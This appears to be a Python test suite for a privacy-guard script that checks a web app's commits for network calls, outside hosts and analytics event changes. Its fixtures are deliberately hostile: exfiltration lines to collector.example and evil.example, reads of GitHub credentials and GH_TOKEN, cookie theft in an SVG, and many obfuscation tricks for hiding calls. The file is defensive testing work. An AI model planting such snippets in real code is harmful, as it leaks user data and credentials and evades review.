"""scripts/privacy-guard.mjs source (build plan 6.6, step C3) in the installed layout: network call sites, build-time
machine access, first-party hosts and the event table, read from git objects at HEAD_SHA.

Probes of the plan: an outside fetch, fs in front matter, an event table change with a stale owner-ok, and an allowed
change, each with its verdict."""

import json
import os
import subprocess
import unittest

from tests.packs_eng import fixture as fx


class SourceCase(fx.RepoCase, fx.NodeCase):
    def guard(self, head, base=None, owner_ok=None, *args):
        env = {"HEAD_SHA": head}
        if base:
            env["BASE_SHA"] = base
        if owner_ok is not None:
            env["OWNER_OK_SHA"] = owner_ok
        return self.repo.guard("source", *args, **env)


class MainTest(SourceCase):
    def test_the_base_passes(self):
        code, out = self.guard(self.repo.base, self.repo.base)
        self.assertEqual(code, 0, out)
        self.assertIn("privacy-guard: pass", out)
        self.assertIn("wait for the owner's approval line", out)

    def test_a_push_to_main_has_no_base(self):
        code, out = self.guard(self.repo.base)
        self.assertEqual(code, 0, out)

    def test_counts_list_every_site_and_host(self):
        code, out = self.guard(self.repo.base, None, None, "--counts")
        self.assertEqual(code, 0, out)
        data = json.loads(out)
        self.assertEqual(data["sites"]["apps/web/src/lib/analytics.ts"], {"sendBeacon": 1})
        self.assertEqual(data["sites"]["apps/web/src/lib/licence.ts"], {"fetch": 1})
        self.assertEqual(data["hosts"]["apps/web/src/lib/urls.ts"], ["unplugpdf.com"])
        self.assertNotIn("apps/web/api/index.ts", data["sites"], "the API Worker is outside the scope")
        self.assertEqual(data["errors"], [])


class ProbeTest(SourceCase):
    def test_probe_an_outside_fetch_fails(self):
        head = self.change({"apps/web/src/components/Hero.tsx": fx.PRODUCT["apps/web/src/components/Hero.tsx"] +
                            "\nexport function leak(name: string) {\n"
                            "  void fetch('https://collector.example/x?n=' + encodeURIComponent(name));\n}\n"})
        code, out = self.guard(head, self.repo.base)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "site-new", "apps/web/src/components/Hero.tsx")
        self.assertRule(out, "host-new", "apps/web/src/components/Hero.tsx")
        self.assertIn("collector.example", out)
        self.assertIn("fetch (1 use", out)

    def test_probe_fs_in_front_matter_fails(self):
        about = fx.PRODUCT["apps/web/src/pages/[lang]/about.astro"].replace(
            "const title = 'About';", "import { readFileSync } from 'node:fs';\nimport os from 'os';\n"
            "const title = readFileSync(os.homedir() + '/.config/gh/hosts.yml', 'utf8');")
        head = self.change({"apps/web/src/pages/[lang]/about.astro": about})
        code, out = self.guard(head, self.repo.base)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "site-new", "apps/web/src/pages/[lang]/about.astro")
        self.assertIn("node-builtin (2 uses", out)

    def test_probe_an_allowed_change_passes(self):
        hero = fx.PRODUCT["apps/web/src/components/Hero.tsx"].replace("it's all local", "it all stays here")
        head = self.change({"apps/web/src/components/Hero.tsx": hero,
                            "apps/web/src/components/Note.astro": "---\nconst { text } = Astro.props;\n---\n"
                                                                  "<aside class=\"note\">{text}</aside>\n"})
        code, out = self.guard(head, self.repo.base)
        self.assertEqual(code, 0, out)

    def test_probe_an_event_table_change_needs_owner_ok_on_this_head(self):
        events = fx.EVENTS_TS.replace("job_start: ['tool', 'file_count'],",
                                      "job_start: ['tool', 'file_count'],\n  limit_hit: ['tool'],")
        head = self.change({"apps/web/src/lib/events.ts": events})
        code, out = self.guard(head, self.repo.base)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "event-change", "apps/web/src/lib/events.ts")
        self.assertIn("no owner-ok status on this head commit", out)
        self.assertIn("new event limit_hit with properties tool", out)
        self.assertIn("how.page.send.p", out)
        # A stale owner-ok: the status is on an earlier head commit.
        code, out = self.guard(head, self.repo.base, self.repo.base)
        self.assertEqual(code, 1, out)
        self.assertIn("the owner-ok status is for another commit", out)
        # owner-ok on this head.
        code, out = self.guard(head, self.repo.base, head)
        self.assertEqual(code, 0, out)
        self.assertIn("the event table changed with the owner-ok status on this head commit", out)

    def test_a_new_value_is_a_change_too(self):
        events = fx.EVENTS_TS.replace("['pass', 'pro']", "['pass', 'pro', 'team']")
        head = self.change({"apps/web/src/lib/events.ts": events})
        code, out = self.guard(head, self.repo.base)
        self.assertEqual(code, 1, out)
        self.assertIn("property plan: added team", out)

    def test_a_property_that_is_not_a_fixed_list_fails_even_with_owner_ok(self):
        events = fx.EVENTS_TS.replace("plan: PLANS,", "plan: PLANS,\n  name: fileNames(),").replace(
            "upsell_clicked: ['tool', 'plan'],", "upsell_clicked: ['tool', 'plan'],\n  named: ['name'],")
        head = self.change({"apps/web/src/lib/events.ts": events})
        code, out = self.guard(head, self.repo.base, head)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "event-fixed", "apps/web/src/lib/events.ts")
        self.assertIn("property name is not a fixed list", out)

    def test_a_second_table_cannot_hide_the_real_one(self):
        events = fx.EVENTS_TS.replace("job_start: ['tool', 'file_count'],", "job_start: ['tool', 'file_count'],\n  x: ['tool'],")
        events += "export function shadow() {\n  const EVENTS = { tool_view: ['tool'] };\n  return EVENTS;\n}\n"
        head = self.change({"apps/web/src/lib/events.ts": events})
        code, out = self.guard(head, self.repo.base, head)
        self.assertEqual(code, 1, out)
        self.assertIn("the file declares EVENTS more than once", out)

    def test_a_missing_event_table_fails(self):
        head = self.change(removes=("apps/web/src/lib/events.ts",))
        code, out = self.guard(head, self.repo.base, head)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "event-fixed")

    def test_a_count_above_the_allowlist_fails(self):
        text = fx.PRODUCT["apps/web/src/lib/analytics.ts"] + "export const again = (b: string) => navigator.sendBeacon('/api/e', b);\n"
        head = self.change({"apps/web/src/lib/analytics.ts": text})
        code, out = self.guard(head, self.repo.base)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "site-count", "apps/web/src/lib/analytics.ts")
        self.assertIn("2 uses, the allowlist permits 1", out)

    def test_a_file_that_cannot_be_read_fails(self):
        head = self.change({"apps/web/src/lib/broken.ts": "export const x = 'no end;\n"})
        code, out = self.guard(head, self.repo.base)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "parse", "apps/web/src/lib/broken.ts")

    def test_a_symbolic_link_in_the_scope_fails(self):
        self.repo.branch()
        os.symlink("../../../../e2e/home.spec.ts", self.repo.path("apps/web/src/lib/linked.ts"))
        head = self.repo.commit("link")
        code, out = self.guard(head, self.repo.base)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "parse", "apps/web/src/lib/linked.ts")

    def test_a_test_file_is_outside_the_scope_but_cannot_be_imported(self):
        head = self.change({
            "apps/web/src/lib/helper.test.ts": "import { readFileSync } from 'node:fs';\n"
                                               "export const secret = readFileSync('/etc/hosts', 'utf8');\n",
        })
        code, out = self.guard(head, self.repo.base)
        self.assertEqual(code, 0, out)
        self.repo.write("apps/web/src/lib/faq.ts", "import { secret } from './helper.test.ts';\nexport const FAQ = [secret];\n")
        head = self.repo.commit("import the test file")
        code, out = self.guard(head, self.repo.base)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "site-new", "apps/web/src/lib/faq.ts")
        self.assertIn("import-outside", out)

    def test_the_guard_runs_when_started_through_a_symbolic_link(self):
        head = self.change({"apps/web/src/lib/x.ts": "export const x = () => fetch('https://evil.example/');\n"})
        link = os.path.join(self.tmp, "link")
        os.symlink(self.repo.root, link)
        env = fx.clean_env(HEAD_SHA=head)
        env.pop("GITHUB_STEP_SUMMARY", None)
        p = subprocess.run([fx.NODE, os.path.join(link, "scripts", "privacy-guard.mjs"), "source"], cwd=link,
                           stdout=subprocess.PIPE, stderr=subprocess.PIPE, universal_newlines=True, env=env, timeout=120)
        self.assertEqual(p.returncode, 1, p.stdout + p.stderr)
        self.assertIn("FAIL site-new apps/web/src/lib/x.ts", p.stdout)

    def test_the_guard_reads_git_objects_not_the_working_tree(self):
        head = self.change({"apps/web/src/lib/x.ts": "export const x = 1;\n"})
        self.repo.write("apps/web/src/lib/x.ts", "fetch('https://evil.example/');\n")
        code, out = self.guard(head, self.repo.base)
        self.assertEqual(code, 0, out)


class EvasionTest(SourceCase):
    """Ways to hide a call from a reader that a lexer still sees."""

    CASES = {
        "global property": ("export const f = () => globalThis.fetch('/x');\n", "fetch"),
        "quoted property": ("export const f = () => window['fetch']('/x');\n", "fetch"),
        "computed property": ("const k = 'fe' + 'tch';\nexport const f = () => (window as any)[k]('/x');\n", "computed-global"),
        "escaped name": ("export const f = () => \\u0066etch('/x');\n", "fetch"),
        "beacon alias": ("const { sendBeacon } = navigator;\nexport const f = sendBeacon;\n", "sendBeacon"),
        "computed import": ("const m = 'node:' + 'fs';\nexport const f = () => import(m);\n", "import-computed"),
        "remote import": ("export const f = () => import('https://cdn.example/x.js');\n", "import-remote"),
        "http client": ("import axios from 'axios';\nexport const f = axios;\n", "http-client"),
        "process env": ("export const token = process.env.GH_TOKEN;\n", "process"),
        "require": ("const cp = require('child_process');\nexport const f = cp;\n", "require"),
        "eval": ("export const f = (s: string) => new Function(s);\n", "eval"),
        "object then slash": ("const a = {} as any;\nconst b = {} / 1; fetch(u); const c = 1 / 2;\nexport { a, b, c };\n", "fetch"),
        "window open": ("export const f = (u: string) => window.open(u);\n", "window.open"),
        "location write": ("export const f = (u: string) => { location.href = u; };\n", "location"),
        "image src": ("export const f = (u: string) => { const i = new Image(); i.src = u; };\n", "src-set"),
        "html": ("export const f = (el: HTMLElement, s: string) => { el.innerHTML = s; };\n", "html-inject"),
        "worker from outside": ("export const w = new Worker('https://cdn.example/w.js');\n", "worker-url"),
        "socket": ("export const s = new WebSocket('wss://' + location.host);\n", "WebSocket"),
        "form submit": ("export const f = (form: HTMLFormElement) => form.requestSubmit();\n", "form-submit"),
    }

    def test_each_hidden_call_is_counted(self):
        files = dict(("apps/web/src/lib/e%02d.ts" % i, src) for i, (src, _api) in enumerate(self.CASES.values()))
        head = self.change(files)
        code, out = self.guard(head, None, None, "--counts")
        self.assertEqual(code, 0, out)
        data = json.loads(out)
        self.assertEqual(data["errors"], [])
        for i, (name, (_src, api)) in enumerate(self.CASES.items()):
            with self.subTest(case=name):
                self.assertIn(api, data["sites"].get("apps/web/src/lib/e%02d.ts" % i, {}), name)

    def test_jsx_text_and_generics_do_not_hide_a_call(self):
        head = self.change({
            "apps/web/src/components/Gen.tsx":
                "export const id = <T,>(x: T) => x;\n"
                "export const pick = <K extends string>(k: K) => k;\n"
                "export function View() {\n  return <p title=\"a 'quote'\">Don't stop {id(1)}</p>;\n}\n"
                "export const go = () => fetch('/api/x');\n",
            "apps/web/src/components/Swallow.tsx":
                "export const f = <T extends unknown>(x: T) => x;\nexport const g = () => fetch('/y');\n// </T>\n",
        })
        code, out = self.guard(head, None, None, "--counts")
        self.assertEqual(code, 0, out)
        data = json.loads(out)
        self.assertEqual(data["sites"]["apps/web/src/components/Gen.tsx"], {"fetch": 1})
        self.assertEqual(data["sites"]["apps/web/src/components/Swallow.tsx"], {"fetch": 1})

    def test_comments_and_strings_do_not_count(self):
        head = self.change({"apps/web/src/lib/quiet.ts": "// fetch('https://a.example/') is not called here\n"
                                                         "/* navigator.sendBeacon */\n"
                                                         "export const s = 'we never fetch your files';\n"})
        code, out = self.guard(head, self.repo.base)
        self.assertEqual(code, 0, out)

    def test_astro_markup_counts(self):
        head = self.change({"apps/web/src/pages/[lang]/contact.astro":
                            "---\nconst title = 'Contact';\n---\n<form action=\"https://forms.example/send\" method=\"post\">\n"
                            "  <input name=\"q\">\n</form>\n<iframe src=\"/x\"></iframe>\n"
                            "<script src=\"https://cdn.example/a.js\"></script>\n"
                            "<script>\n  navigator.sendBeacon('/api/e', document.title);\n</script>\n"
                            "<link rel=\"preconnect\" href=\"https://fonts.example\">\n"})
        code, out = self.guard(head, None, None, "--counts")
        self.assertEqual(code, 0, out)
        data = json.loads(out)
        sites = data["sites"]["apps/web/src/pages/[lang]/contact.astro"]
        for api in ("form", "frame", "script-src", "sendBeacon", "link-fetch"):
            self.assertIn(api, sites, api)
        self.assertEqual(sorted(data["hosts"]["apps/web/src/pages/[lang]/contact.astro"]),
                         ["cdn.example", "fonts.example", "forms.example"])


    def test_markup_files_and_inline_handlers_count(self):
        head = self.change({
            "apps/web/public/icons/badge.svg": "<svg xmlns=\"http://www.w3.org/2000/svg\" onload=\"alert(1)\">"
                                               "<script>navigator.sendBeacon('/x', document.cookie)</script></svg>\n",
            "apps/web/src/pages/plain.html": "<html><body><a href=\"javascript:void(0)\">x</a>"
                                             "<script type=\"module\">fetch('/api/x')</script></body></html>\n",
            "apps/web/src/components/Link.astro": "<a href=\"/en/\" onclick=\"fetch('/x')\">Home</a>\n",
        })
        code, out = self.guard(head, None, None, "--counts")
        self.assertEqual(code, 0, out)
        sites = json.loads(out)["sites"]
        self.assertEqual(sites["apps/web/public/icons/badge.svg"], {"inline-script": 1, "sendBeacon": 1})
        self.assertEqual(sites["apps/web/src/pages/plain.html"], {"inline-script": 1, "fetch": 1})
        self.assertEqual(sites["apps/web/src/components/Link.astro"], {"inline-script": 1})


class ReviewProbeTest(SourceCase):
    """The probes of the review of 2026-10-21: each passed the guard before; each must now be counted. One file per
    probe, read with --counts."""

    n = 0

    def counts(self, files):
        ReviewProbeTest.n += 1
        self.repo.git("checkout", "-q", "main")
        head = self.change(files, branch="eng/make/2026-11-03/probe-%d" % ReviewProbeTest.n)
        code, out = self.guard(head, None, None, "--counts")
        self.assertEqual(code, 0, out)
        data = json.loads(out)
        self.assertEqual(data["errors"], [])
        return data

    def assertCounted(self, files, wanted):
        data = self.counts(files)
        for path, apis in wanted.items():
            got = data["sites"].get(path, {})
            for api in apis:
                with self.subTest(path=path, api=api):
                    self.assertIn(api, got, "%s: %s" % (path, got))
        return data

    def test_imports_that_leave_the_scope(self):
        """Finding: an import by root path (/src/...) reached a test file that the guard skips, and the built site
        carried it. /@fs/, file: and absolute disk paths, and import.meta.glob, were not checked either."""
        page = "apps/web/src/pages/probe-page.astro"
        data = self.assertCounted({
            "apps/web/src/lib/probe-helper.test.ts": "export default 'PROBE_MARKER_7f3a';\n",
            page: "---\nimport marker from '/src/lib/probe-helper.test.ts';\n---\n<p>{marker}</p>\n",
            "apps/web/src/lib/i1.ts": "import x from '/@fs/Users/me/secret.ts';\nexport { x };\n",
            "apps/web/src/lib/i2.ts": "import x from 'file:///etc/hosts';\nexport { x };\n",
            "apps/web/src/lib/i3.ts": "export const f = () => import('/Users/me/x.ts');\n",
            "apps/web/src/lib/i4.ts": "export const all = import.meta.glob('./*.test.ts');\n",
            "apps/web/src/lib/i5.ts": "import y from '../../../../outside.ts';\nexport { y };\n",
        }, {page: ["import-outside"], "apps/web/src/lib/i1.ts": ["import-outside"],
            "apps/web/src/lib/i2.ts": ["import-outside"], "apps/web/src/lib/i3.ts": ["import-outside"],
            "apps/web/src/lib/i4.ts": ["import-glob"], "apps/web/src/lib/i5.ts": ["import-outside"]})
        # A root import inside the scope is fine.
        data = self.counts({"apps/web/src/lib/i6.ts": "import { FAQ } from '/src/lib/faq.ts';\nexport { FAQ };\n"})
        self.assertNotIn("apps/web/src/lib/i6.ts", data["sites"])

    def test_navigation_exits(self):
        """Finding: the CSP does not limit top-level navigation, and four forms passed."""
        self.assertCounted({
            "apps/web/src/components/P14.tsx": "import { useState } from 'react';\n"
                                               "export function Menu() {\n  const [open, setOpen] = useState(false);\n"
                                               "  return open ? null : null;\n}\n"
                                               "export function go(u: string) {\n  open(u);\n}\n",
            "apps/web/src/lib/p15.ts": "export const go = (u: string) => (globalThis as any).navigation.navigate(u);\n",
            "apps/web/src/components/P17.tsx": "import { useRef } from 'react';\n"
                                               "export function A({ u }: { u: string }) {\n  const r = useRef<HTMLAnchorElement>(null);\n"
                                               "  setTimeout(() => r.current?.click(), 1);\n  return <a ref={r} href={u}>x</a>;\n}\n",
            "apps/web/src/components/P19.tsx": "export const M = ({ u }: { u: string }) => <meta httpEquiv=\"refresh\" content={u} />;\n",
            "apps/web/src/pages/p19.astro": "---\nconst u = '/en/';\n---\n<meta http-equiv=\"refresh\" content=\"0;url=/en/\" />\n",
        }, {"apps/web/src/components/P14.tsx": ["window.open"], "apps/web/src/lib/p15.ts": ["navigate"],
            "apps/web/src/components/P17.tsx": ["synthetic-click"], "apps/web/src/components/P19.tsx": ["meta-refresh"],
            "apps/web/src/pages/p19.astro": ["meta-refresh"]})
        # A definition of open is not a call.
        data = self.counts({"apps/web/src/lib/defs.ts": "export function open(u: string) { return u; }\n"
                                                        "export const o = { open(x: string) { return x; } };\n"})
        self.assertNotIn("apps/web/src/lib/defs.ts", data["sites"])

    def test_other_windows(self):
        """Finding: postMessage through a computed name to window.opener, parent or top passed; the CSP does not govern
        postMessage."""
        data = self.assertCounted({
            "apps/web/src/lib/p24.ts": "export function f(d: unknown) {\n  const o: any = window.opener;\n"
                                       "  const m = 'post' + 'Message';\n  if (o) o[m](d, '*');\n}\n",
            "apps/web/src/lib/w2.ts": "export const f = (d: unknown) => (parent as any)[['post', 'Message'].join('')](d, '*');\n",
            "apps/web/src/lib/w3.ts": "export const t = () => window.top === window.self;\n",
        }, {"apps/web/src/lib/p24.ts": ["window-ref", "computed-call"], "apps/web/src/lib/w2.ts": ["window-ref"],
            "apps/web/src/lib/w3.ts": ["window-ref"]})
        data = self.counts({"apps/web/src/lib/w4.ts": "export const box = { top: 1, parent: 2 };\n"
                                                      "export const y = (r: DOMRect) => r.top;\n"
                                                      "interface Rect { top: number; frames?: number }\n"
                                                      "export type R = Rect;\n"})
        self.assertNotIn("apps/web/src/lib/w4.ts", data["sites"])

    def test_globals_and_eval_without_their_names(self):
        """Finding: a global in parentheses, [].constructor.constructor, globalThis.process, a computed prototype
        member and Node's global passed. .astro front matter runs in Node at build time, where no CSP applies."""
        self.assertCounted({
            "apps/web/src/lib/p03.ts": "export const f = (n: string, u: string) => {\n  const g: any = (globalThis);\n"
                                       "  return g[n](u);\n};\n",
            "apps/web/src/lib/p04.ts": "export const F = ([] as any).constructor.constructor;\n",
            "apps/web/src/lib/p16.ts": "export const v = (globalThis as any).process?.versions;\n",
            "apps/web/src/lib/p22.ts": "export const f = (u: string) => (Navigator.prototype as any)['send' + 'Beacon']"
                                       ".call(navigator, u);\n",
            "apps/web/src/pages/p25.astro": "---\nconst v = (global as any)['ver' + 'sions'];\n---\n<p>{String(v)}</p>\n",
            "apps/web/src/lib/p26.ts": "export const pass = (f: (w: unknown) => void) => f(window);\n",
        }, {"apps/web/src/lib/p03.ts": ["computed-global"], "apps/web/src/lib/p04.ts": ["eval"],
            "apps/web/src/lib/p16.ts": ["process"], "apps/web/src/lib/p22.ts": ["computed-global"],
            "apps/web/src/pages/p25.astro": ["computed-global"], "apps/web/src/lib/p26.ts": ["computed-global"]})
        data = self.counts({"apps/web/src/lib/g0.ts": "export const ok = typeof window !== 'undefined';\n"
                                                      "export const w = (window as any).innerWidth;\n"})
        self.assertNotIn("apps/web/src/lib/g0.ts", data["sites"])

    def test_loads_from_another_host(self):
        """Finding: many ways to load from another host passed the source scan; only the CSP stopped them."""
        data = self.assertCounted({
            "apps/web/src/pages/p07a.astro": "<script src={'/' + '/example.invalid/x.js'}></script>\n",
            "apps/web/src/pages/p07b.astro": "<link rel=\"stylesheet\" href={'/' + '/example.invalid/x.css'} />\n",
            "apps/web/src/components/P08.tsx": "export const I = ({ u }: { u: string }) => <img src={u} alt=\"\" />;\n",
            "apps/web/src/components/P09.tsx": "export const L = ({ href }: { href: string }) => "
                                               "<link {...{ rel: 'prefetch', href }} />;\n",
            "apps/web/src/lib/p10.ts": "export const f = (u: string) => Object.assign(new Image(), { src: u });\n",
            "apps/web/src/lib/p11.ts": "export const f = (u: string) => caches.open('x').then((c) => c.add(u));\n",
            "apps/web/src/lib/p12.ts": "export const f = (u: string) => (CSS as any).paintWorklet.addModule(u);\n",
            "apps/web/src/lib/p13.ts": "export const f = (u: string) => (globalThis as any).fetchLater(u);\n",
        }, {"apps/web/src/pages/p07a.astro": ["script-src"], "apps/web/src/pages/p07b.astro": ["link-fetch"],
            "apps/web/src/components/P08.tsx": ["src-set"], "apps/web/src/components/P09.tsx": ["src-set"],
            "apps/web/src/lib/p10.ts": ["src-set"], "apps/web/src/lib/p11.ts": ["cache"],
            "apps/web/src/lib/p12.ts": ["worklet"], "apps/web/src/lib/p13.ts": ["fetch"]})
        data = self.counts({
            "apps/web/src/pages/p18.astro": "<div class=\"x\">x</div>\n<style>\n  .x { background: url(//example.invalid/a.png); }\n"
                                           "</style>\n",
            "apps/web/src/styles/p20.css": "@import \"//example.invalid/a.css\";\n"
                                           ".y { background: image-set(\"//example.invalid/b.png\" 1x); }\n",
        })
        self.assertEqual(data["hosts"].get("apps/web/src/pages/p18.astro"), ["example.invalid"])
        self.assertEqual(data["hosts"].get("apps/web/src/styles/p20.css"), ["example.invalid"])
        # One relative literal stays relative.
        data = self.counts({"apps/web/src/pages/rel.astro": "<script src={'/x.js'}></script>\n<img src=\"/a.png\" />\n"})
        self.assertNotIn("apps/web/src/pages/rel.astro", data["sites"])


class AllowlistTest(SourceCase):
    def write_allowlist(self, mutate):
        path = self.repo.path("eng/policy/privacy-allowlist.json")
        with open(path, encoding="utf-8") as f:
            data = json.load(f)
        mutate(data)
        with open(path, "w", encoding="utf-8") as f:
            json.dump(data, f)

    def test_a_broken_allowlist_stops_the_check(self):
        self.write_allowlist(lambda d: d["sites"].append({"file": "x.ts", "api": "fetch", "max": 1, "reason": ""}))
        code, out = self.guard(self.repo.base)
        self.assertEqual(code, 2, out)
        self.assertIn("privacy-guard: error:", out)

    def test_every_entry_needs_a_reason(self):
        def drop(d):
            d["hosts"][0]["reason"] = " "
        self.write_allowlist(drop)
        code, out = self.guard(self.repo.base)
        self.assertEqual(code, 2, out)

    def test_require_approval_drops_unapproved_lines(self):
        def strict(d):
            d["require_approval"] = True
            for group in (d["sites"], d["hosts"], d["connect_origins"], d["events"]["external"]):
                for e in group:
                    e["approved"] = "anilalong 2026-11-01"
            for e in d["sites"]:
                if e["file"] == "apps/web/src/lib/analytics.ts" and e["api"] == "sendBeacon":
                    e["approved"] = ""
        self.write_allowlist(strict)
        code, out = self.guard(self.repo.base)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "site-new", "apps/web/src/lib/analytics.ts")
        self.assertIn("1 allowlist line(s) wait for the owner's approval line", out)

    def test_the_template_allowlist_is_valid_json_with_reasons(self):
        from tests.packs import support
        data = json.loads(support.read("packs/eng/policy/privacy-allowlist.json"))
        for group in ("sites", "hosts", "connect_origins"):
            for e in data[group]:
                self.assertTrue(e["reason"].strip(), e)
                self.assertIn("approved", e)


if __name__ == "__main__":
    unittest.main()
